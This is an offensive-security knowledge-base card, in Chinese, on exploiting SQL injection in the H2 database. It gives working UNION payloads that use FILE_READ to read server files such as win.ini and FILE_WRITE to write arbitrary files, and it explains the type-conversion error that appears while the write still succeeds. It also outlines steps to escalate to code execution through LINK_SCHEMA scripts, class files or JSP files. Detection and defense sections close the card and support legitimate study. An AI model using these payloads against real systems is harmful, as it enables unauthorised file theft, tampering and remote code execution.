---
id: web-java-component-h2-sqli-file-read-file-write
title: H2 SQL 注入任意文件读写：union select FILE_READ 读文件、FILE_WRITE 写文件——写函数返回字节数导致 union 列类型冲突报错，但文件已落盘
type: scenario
domain: web
path: web/java/component
technique: h2-sqli-file-read-file-write-union
tags:
- java
- h2
- sqli
- file-read
- file-write
- union-select
- admin
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1083
  verified_at: '2026-12-12T17:43:41+08:00'
  notes: 已对照原文及全部16张图核对：FILE_READ单参BLOB双参CLOB与classpath前缀、FILE_WRITE返回字节数、union列类型统一导致NumberFormatException但文件已落盘，均有源代码截图与报错栈/资源管理器test.txt证据；admin权限前提与文档一致；原文未标注H2受影响版本，affected_versions未填；无CVE无赛事名
url: /docs/web/java/component/web-java-component-h2-sqli-file-read-file-write/
draft: false
kb_aliases:
- H2 file_read 读文件
- H2 file_write 写文件
- H2 注入任意文件读取
- H2 注入任意文件写入
- FILE_WRITE NumberFormatException
- union select 列类型冲突
---

## 一句话结论

H2 注入点只要能执行 SELECT 表达式，就可用内置函数直接读写数据库服务器文件：`union select 1,FILE_READ('C:/windows/win.ini',NULL),'1'--` 把文件内容作为结果集返回（单参数返回 BLOB、双参数第二参为字符集并返回 CLOB，支持文件 URL 与 `classpath:` 前缀，需管理员权限）；写文件用 `FILE_WRITE('content','E:/test.txt')` 把第一参数（blob 内容）写入指定路径并返回写入字节数——由于 H2 按结果值统一 union 列类型，FILE_WRITE 的数值返回会把该列强制为数值型，原查询行的字符串（如 `admin`）转换数值失败抛 `NumberFormatException`/Data conversion error，但文件在报错前已落盘，报错不影响写文件结果。

## 原理

- **内置文件函数**（官方文档）：`FILE_READ(fileNameString [, encodingString])` 返回文件内容——只给文件名时以 BLOB 返回，给两个参数时第二参数为字符集（`NULL` 表示系统默认）并以 CLOB 返回；文件名和 URL 均支持，读 classpath 用 `classpath:` 前缀；执行需要管理员权限。`FILE_WRITE(blobValue, fileNameString)` 把内容写入文件并返回写入的字节数；需要目标目录写权限与管理员权限。
- **注入即原语**：登录/查询处字符串拼接（如 `String.format("select * from users where username = '%s'", ...)`）命中 H2 时，union select 的表达式位可放任意函数；`FILE_READ` 的返回值直接出现在结果集列里（原文读出 `C:/windows/win.ini` 全部内容），`FILE_WRITE` 完成任意文件写入。H2 以应用进程身份运行，读写范围受进程权限约束（常以 sa/admin、系统服务账号运行）。
- **列类型与报错的来龙去脉**：`select * from users where username='admin' union select 1,file_write('test','E:/test.txt'),'1'--` 中，H2 需要对 union 各列做类型统一；`FILE_WRITE` 返回 BIGINT，使第 2 列被推为数值型，而原 users 行第 2 列是字符串 `admin`，转数值时抛 `Data conversion error converting "admin"`（底层 `NumberFormatException`）。文件写入发生在结果集构建阶段，异常在转换阶段抛出——所以「报错了但文件已成功写入」（原文现象：`E:/test.txt` 落地成功）。原文留下的疑问（“为什么 union 后面的结果会到第一行”）本质是 union 类型统一与报错时机问题，不影响利用。
- **规避类型冲突**：把 `FILE_WRITE` 放在原查询中本来就是数值/可转数值的列位，或让该列取值统一可转数值（如其它行也用数值/`CAST(NULL AS BIGINT)` 对齐）；读文件用 `FILE_READ`（字符串/CLOB）放在字符串列即可正常回显。
- **为什么 H2 特别危险**：内嵌数据库默认启用强文件、JDBC、代码编译能力（FILE_READ/FILE_WRITE/LINK_SCHEMA/CREATE ALIAS），且业务常以 sa/admin 连接，注入直接获得文件系统原语，可进一步读配置凭据、写脚本/类/计划任务落点升级为 RCE。

## 触发条件

- 目标使用 H2，注入点可执行 SELECT 表达式（union select / 函数调用；单语句场景同样适用）。
- 数据库用户具备管理员权限（两个函数均要求 admin）。
- 读：进程对目标文件有读权限（Windows 可读 `C:/windows/win.ini`、Linux 可读 `/etc/passwd`、应用配置/源码）。
- 写：进程对目标目录有写权限（工作目录、Web 目录、临时目录、计划任务目录等），且 H2 版本未禁用函数或限制路径。

## 利用步骤

1. 回显确认：`admin' union select 1,h2version(),'1'--`，确认注入与结果集回显（或报错回显/布尔）。
2. 任意文件读取：`admin' union select 1,file_read('C:/windows/win.ini',NULL),'1'--`；把路径换成应用配置、源码、凭据文件，按需调整 `../` 层数与盘符。
3. 任意文件写入：`admin' union select 1,file_write('<内容>','E:/test.txt'),'1'--`；出现 `NumberFormatException`/Data conversion error 属预期，用第 2 步的 FILE_READ 读回 `E:/test.txt` 验证内容已落盘。
4. 升级利用：把 FILE_WRITE 与 LINK_SCHEMA 组合——先写 SQL 脚本（如 hello.sql）到工作目录，再用 `link_schema(...,'jdbc:h2:...;INIT=RUNSCRIPT FROM ''./hello.sql''',...)` 本地执行；或写恶意 .class 供 `Class.forName` 加载、写 JSP/计划任务落点（视部署与权限）。

## PoC

```sql
-- 读文件（原文读出 win.ini 全文）
admin' union select 1,file_read('C:/windows/win.ini',NULL),'1'--

-- 写文件（返回字节数 -> 列类型被推为数值型，admin 转数值报错，但文件已写出）
admin' union select 1,file_write('test','E:/test.txt'),'1'--
```

```text
原文报错（节选）：
org.h2.jdbc.JdbcSQLDataException: Data conversion error converting "admin"; SQL statement:
select * from users where username = 'admin' union select 1,file_write('test','E:/test.txt'),'1'-- [22018-214]
Caused by: java.lang.NumberFormatException: For input string: "admin"
```

说明：`FILE_WRITE` 第一个参数是写入内容（blob），第二个参数是目标路径；报错后文件仍可在目标路径找到。

## 变体与关联

- 产品化同族：[[web-java-component-skywalking-graphql-metricname-sqli-h2-file-write-link-schema-rce]]（file_write 写恶意 class + LINK_SCHEMA 加载 + file_read 回显的完整 RCE 链）、[[web-java-component-wso2-ndatasourceadmin-h2-validationquery-file-read]]（CSVWRITE+FILE_READ 写 webapp 读 flag）。
- 写出的脚本作为二次入口：[[web-java-component-h2-sqli-link-schema-jdbc-init-jndi]]（写 hello.sql 后 LINK_SCHEMA INIT=RUNSCRIPT 本地执行）——写文件与 LINK_SCHEMA 组合可绕过“不出网”限制。
- 受限环境的文件/代码执行替代：[[web-java-component-h2-create-alias-file-write-system-load]]（CREATE ALIAS 写 .so + System.load）。
- 其它数据库的文件原语对照：PostgreSQL `pg_read_file`/`COPY TO PROGRAM`、MySQL `INTO OUTFILE`、HSQLDB `LOAD_FILE/TEXT TABLE` 等既有卡。
- 边界：数据库用户非 admin、函数被版本/配置禁用、进程权限不足以读目标文件或写目标目录、路径不存在时失败；写 Web 目录能否利用取决于部署（静态目录、JSP 解析等）。

## 检测与防御

- 检测：SQL 日志/报错文本出现 `FILE_READ`、`FILE_WRITE`、`h2version()`、`union select`；报错中的 `Data conversion error`/`NumberFormatException` 伴随函数调用；应用进程异常读取系统文件（win.ini、/etc/passwd）或在工作目录/web 目录生成非业务文件。
- 防御：SQL 参数化，禁止拼接；H2 账号降权（非 admin 时函数不可用）；生产环境避免使用 H2/默认 sa 账号；限制应用进程的文件读写与目录权限（最小权限、只读写必要目录、Web 目录不可执行脚本）；升级并按 H2 安全公告收紧危险函数。
- 响应：一旦确认注入，按「源码/配置已泄露 + 可能已写文件」处置：轮换凭据、检查工作目录与 Web 目录新增文件、审计计划任务与进程。
